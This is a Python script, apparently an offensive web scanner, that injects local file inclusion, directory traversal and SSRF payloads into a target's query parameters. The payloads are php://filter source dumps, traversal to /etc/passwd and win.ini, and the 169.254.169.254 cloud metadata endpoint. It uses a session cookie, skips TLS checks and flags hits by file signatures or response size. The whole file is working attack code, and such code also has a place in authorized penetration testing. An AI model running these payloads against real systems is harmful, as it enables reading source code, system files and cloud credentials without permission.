#!/usr/bin/env python3
import argparse
import re
import sys
import requests
import urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --- PAYLOAD GENERATION ---
def generate_payloads():
    payloads = [
        # The "Silver Bullet" for PHP (Dumps source code as Base64)
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/convert.base64-encode/resource=include.php",
        
        # Standard SSRF/RFI
        "http://127.0.0.1/",
        "http://example.com",
        "http://169.254.169.254/latest/meta-data/",
        
        # Absolute Paths
        "/etc/passwd",
        "C:/Windows/win.ini"
    ]
    
    # Generate Directory Traversal (Depth 1 to 12)
    # Covers both Linux (etc/passwd) and Windows (Windows/win.ini)
    for i in range(1, 12):
        traversal = "../" * i
        payloads.append(f"{traversal}etc/passwd")
        payloads.append(f"{traversal}Windows/win.ini")
        payloads.append(f"{traversal}boot.ini")
        
    return payloads

# Regex for undeniable proof
PROOF_RE = re.compile(
    r"(root:x:0:0|daemon:|Example Domain|\[extensions\]|\[boot loader\]|PD9waH|TVqQAAMAAAAEAAAA)",
    flags=re.IGNORECASE,
)
# Note: PD9waH is '<?php' in Base64 (PHP Filter signature)
# Note: TVqQAAM is 'MZ' header in Base64 (Windows EXE/DLL signature)

def parse_args():
    p = argparse.ArgumentParser()
    p.add_argument("--url", required=True)
    p.add_argument("--params", help="Comma-separated params")
    p.add_argument("--cookie", help="Session Cookie")
    p.add_argument("--threads", type=int, default=5)
    p.add_argument("--timeout", type=float, default=5.0)
    p.add_argument("--outfile", default="ssrf_results.csv")
    return p.parse_args()

def get_response(url, cookie):
    headers = {"User-Agent": "Depi-SSRF/1.0"}
    if cookie: headers["Cookie"] = cookie
    try:
        return requests.get(url, headers=headers, timeout=5, verify=False, allow_redirects=True)
    except:
        return None

def worker_task(target_url, param, payload, cookie, baseline_len):
    parsed = urlparse(target_url)
    qs = dict(parse_qsl(parsed.query))
    qs[param] = payload
    final_url = urlunparse(parsed._replace(query=urlencode(qs)))

    resp = get_response(final_url, cookie)
    if not resp: return None

    current_len = len(resp.text)
    diff = current_len - baseline_len

    # DETECTION 1: Regex Match (Content)
    if PROOF_RE.search(resp.text):
        match = PROOF_RE.search(resp.text).group(0)
        print(f"[+] FOUND (Signature): {payload} -> Found '{match[:20]}...'")
        return True

    # DETECTION 2: Significant Size Change (> 500 bytes or huge drop)
    # PHP Filter base64 dumps are usually HUGE compared to baseline
    if diff > 500:
        print(f"[+] FOUND (Size Anomaly): {payload} -> +{diff} bytes larger")
        return True
        
    return None

def main():
    args = parse_args()
    
    print("[*] Establishing Baseline...")
    base_resp = get_response(args.url, args.cookie)
    if not base_resp or "Login" in base_resp.text:
        print("[-] Error: Auth failed or target down.")
        sys.exit(1)
    
    baseline_len = len(base_resp.text)
    print(f"[*] Baseline Size: {baseline_len} bytes")

    params_to_test = []
    if args.params: params_to_test = args.params.split(',')
    else: params_to_test = [k for k, v in parse_qsl(urlparse(args.url).query)]

    payloads = generate_payloads()
    print(f"[*] Generated {len(payloads)} payloads (Depth 1-12, Wrappers, OS checks).")
    
    print(f"[*] Scanning parameters: {params_to_test}")
    
    jobs = []
    for param in params_to_test:
        for payload in payloads:
            jobs.append((args.url, param, payload))

    found = False
    with ThreadPoolExecutor(max_workers=args.threads) as exe:
        futures = [exe.submit(worker_task, url, p, pay, args.cookie, baseline_len) for url, p, pay in jobs]
        for f in as_completed(futures):
            if f.result(): found = True

    if not found:
        print("[-] Scan finished. No vulnerabilities found.")
    else:
        print("[+] Scan finished successfully.")

if __name__ == "__main__":
    main()
